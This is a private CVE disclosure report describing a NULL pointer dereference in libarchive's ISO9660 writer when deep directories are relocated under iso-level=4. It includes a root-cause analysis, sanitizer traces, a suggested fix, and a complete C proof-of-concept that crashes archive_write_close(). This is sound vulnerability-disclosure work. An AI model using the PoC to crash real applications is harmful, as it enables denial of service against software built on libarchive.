
# CVE Submission Report #1 — libarchive ISO9660 writer NULL pointer dereference (READ) in `set_directory_record()`

> **Private disclosure notice.** This report is intended for the libarchive
> security team (`security@libarchive.de`) and GitHub *Private** Vulnerability
> **Report* only. Per libarchive `SECURITY.md`, do **not** open a public issue.
> Requested embargo window: 90 days.

---

## Title (for the report form)

NULL pointer dereference (READ, CWE-476) in libarchive ISO9660 writer's `set_directory_record()` when a directory deeper than 8 levels is relocated to `rr_moved` — crashes `archive_write_close()` since the ISO writer was introduced in 2011

## Summary

`archive_write_set_format_iso9660.c` relocates directories that exceed the
ISO9660 8-level nesting limit into the RRIP `rr_moved` directory via
`isoent_rr_move_dir()`, which demotes the original node with
`curent->dir = 0;` — **but leaves that node linked in its**** parent's
**`subdirs`** list**. When `iso-level=4` raises `vdd->max_depth`, the walker in
`write_directory_descriptors()` still descends into the demoted node, and
`set_directory_record()` — seeing `->dir == 0` — treats it as a *regular
**file* and dereferences `file->cur_content`, which was never allocated for a
relocated directory. The result is a NULL read at address `0x18` and an
immediate `SIGSEGV` inside `archive_write_close()`.

The crash requires **no malformed data whatsoever** — only a legitimately
deep directory path and one non-default writer option (`iso-level=4`).

## Affected versions

- **Dynamically verified:** v3.6.2, v3.7.5, and current master `79c571f8`
(2026-10-21) — all crash.
- **Code inspection:** the defective sequence is byte-identical in every
release from v3.4.3 through v3.7.5 (`git log -S` shows the pattern was
introduced by commit `9d72ea76` "Introduce ISO writer", 2011, and never
changed since). This is **not a regression** — it has shipped for \~15 years.
- **Architecture:** reproduced on both x86\_64 and i386. A clean x86\_64 build
with **no sanitizers** exits with `SIGSEGV` (139).

## Steps to reproduce

Build (64-bit, no sanitizers needed):

```sh
git clone https://github.com/libarchive/libarchive && cd libarchive
./build/ci_build.sh          # or: autoreconf -i && ./configure && make

gcc -g -O1 -I libarchive -I . \
    poc_libarchive_iso9660_null_deref.c \
    ./.libs/libarchive.a -lz -lbz2 -llzma -lzstd -lpthread -ldl -o poc
./poc                        # -> Segmentation fault
```

(32-bit + sanitizers variant: `gcc -m32 -g -O1 -fsanitize=address,undefined ...`)

### Observed output (x86\_64, no sanitizer)

```
libarchive iso9660 writer NULL deref PoC
pathname: abc/bcd/cde/def/efg/fgh/ghi/hij/ijk (9 components)
calling archive_write_close() ...
[1] 12345 segmentation fault  ./poc
EXIT=139   (128 + 11 = SIGSEGV)
```

### Observed stack (i386, ASAN+UBSAN)

```
../libarchive/archive_write_set_format_iso9660.c:3477:27: runtime error:
    member access within null pointer of type 'struct content'
==ERROR: AddressSanitizer: SEGV on unknown address 0x00000018
The signal is caused by a READ memory access.
    #0 set_directory_record        archive_write_set_format_iso9660.c:3477
    #1 _write_directory_descriptors                     ...:4366   (depth=8)
    #2 write_directory_descriptors                      ...:4418
    #3 iso9660_close                                    ...:2073
    #4 _archive_write_close                             archive_write.c:659
    #5 archive_write_close                              archive_virtual.c:67
    #6 main                                             poc...c:159
```

(On release v3.7.5 the same crash occurs at `:3487` due to line drift.)

## Root cause

Four steps:

1. ISO9660 caps directory nesting at 8 levels. A deeper tree causes
`isoent_rr_move_dir()` to relocate the overflowing directories into
`rr_moved` and **demote** the original node:
   ```c
   curent->dir = 0;   /* archive_write_set_format_iso9660.c:6754 */
   ```
2. `iso-level=4` raises `vdd->max_depth`, so the walk in
`write_directory_descriptors()` descends into that `subdirs` entry and
calls `_write_directory_descriptors(a, vdd, np, depth)` for it.
3. That function immediately writes the node's own SELF directory record,
entering `set_directory_record()`, which now treats the node as a
**regular file** because `->dir == 0`:
   ```c
   if (xisoent->dir)
           flag = FILE_FLAG_DIRECTORY;
   else {
           if (file->cur_content->next != NULL)      /* <-- :3477  CRASH */
                   flag = FILE_FLAG_MULTI_EXTENT;
           ...
           set_num_733(bp+3,  file->cur_content->location);        /* :3490 */
           set_num_733(bp+11, (uint32_t)file->cur_content->size);  /* :3496 */
   ```
4. A relocated directory has no data extent, so `file->cur_content` is NULL
— the read of `->next` faults at address `0x18`.

gdb frame `#1` shows `depth=8, t=DIR_REC_SELF`, i.e. the crash happens while
writing the SELF ("`.`") record of the relocated node itself, **before** any
child expansion — no symlink/hardlink/xattr is involved.

## Suggested fix

Fix at the walker level, not the dereference level:

```c
/* in write_directory_descriptors() */
if (!np->dir)
        continue;
```

**Patching line 3477 alone is NOT sufficient**: the same NULL pointer is
re-dereferenced at `:3490` and `:3496` (observed during patch testing — the
crash simply moves 13 lines down). The skip-in-walker fix above was verified
to fix this PoC at every depth while normal images still round-trip
correctly (read-back with `archive_read_support_format_iso9660()` lists all
entries).

## Impact

Denial of Service (CWE-476). A NULL read at a fixed address — no
read/write primitive, no control over the faulting pointer, no impact on
confidentiality or integrity.

Any application that uses libarchive to write an ISO9660 image from an
attacker-influenced directory tree is exposed: libarchive ships in
bsdtar/bsdcpio and is depended on by pacman, cmake, flatpak, homebrew and
much of the Windows ecosystem. A 9-level-deep path is enough; no malformed
data is required.

CVSS 3.1 estimate: `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**
(`AV:L` = 6.2 if the product is treated as a local archiver).

## Relationship to a second, independent report

I am filing a **second, separate** report for a NULL **write** at address 0
in `set_directory_record_rr()` (the Rock Ridge "SL" generator, master
`:3146`). The two bugs are in different functions with different faulting
operations (READ 0x18 vs WRITE 0x0) and are proven independent by patch
cross-testing: applying this report's fix does not affect the other crash,
and vice versa. **They should receive separate CVE IDs.**

---

## Appendix — full PoC source (`poc_libarchive_iso9660_null_deref.c`)

```c
#include <stdio.h>
#include <string.h>
#include <sys/stat.h>
#include <archive.h>
#include <archive_entry.h>

#define DIR_DEPTH 9		/* >= 9 components triggers it; 8 is fine */

int main(void)
{
	struct archive *a;
	struct archive_entry *e;
	char path[512];
	int i;

	/*
	 * Build a pathname made of DIR_DEPTH components, e.g.
	 *   abc/bcd/cde/def/efg/fgh/ghi/hij/ijk
	 * The first DIR_DEPTH-1 components implicitly become directories,
	 * the last one is a zero sized regular file.  Nothing else is needed.
	 */
	path[0] = '\0';
	for (i = 0; i < DIR_DEPTH; i++) {
		char comp[8];
		int j;
		if (i)
			strcat(path, "/");
		for (j = 0; j < 3; j++)
			comp[j] = (char)('a' + (char)((i + j) % 26));
		comp[3] = '\0';
		strcat(path, comp);
	}

	printf("libarchive iso9660 writer NULL deref PoC\n");
	printf("pathname: %s (%d components)\n", path, DIR_DEPTH);
	fflush(stdout);

	a = archive_write_new();
	if (a == NULL) {
		printf("archive_write_new failed\n");
		return 1;
	}
	archive_write_set_format_iso9660(a);
	archive_write_add_filter_none(a);

	/* The only non-default option that is required. */
	archive_write_set_option(a, "iso9660", "iso-level", "4");

	if (archive_write_open_filename(a, "/dev/null") != ARCHIVE_OK) {
		printf("open failed: %s\n", archive_error_string(a));
		return 1;
	}

	e = archive_entry_new();
	archive_entry_set_pathname(e, path);
	archive_entry_set_mode(e, S_IFREG | 0644);
	archive_entry_set_size(e, 0);
	if (archive_write_header(a, e) != ARCHIVE_OK)
		printf("write_header: %s\n", archive_error_string(a));
	archive_entry_free(e);

	printf("calling archive_write_close() ...\n");
	fflush(stdout);

	/* <-- crash here */
	if (archive_write_close(a) != ARCHIVE_OK)
		printf("close: %s\n", archive_error_string(a));

	archive_write_free(a);
	printf("no crash (unexpected)\n");
	return 0;
}
```

---

*Reporter notes: discovered through targeted fuzzing of the ISO9660** writer
**harness with automated delta-debugging minimization; the reproducer above** was
**rewritten by hand to use only the public libarchive API. Full** evidence
**traces (ASAN/UBSAN on master/3.6.2/3.7.5, gdb backtraces, version** matrix
**with git provenance) are available on request.*
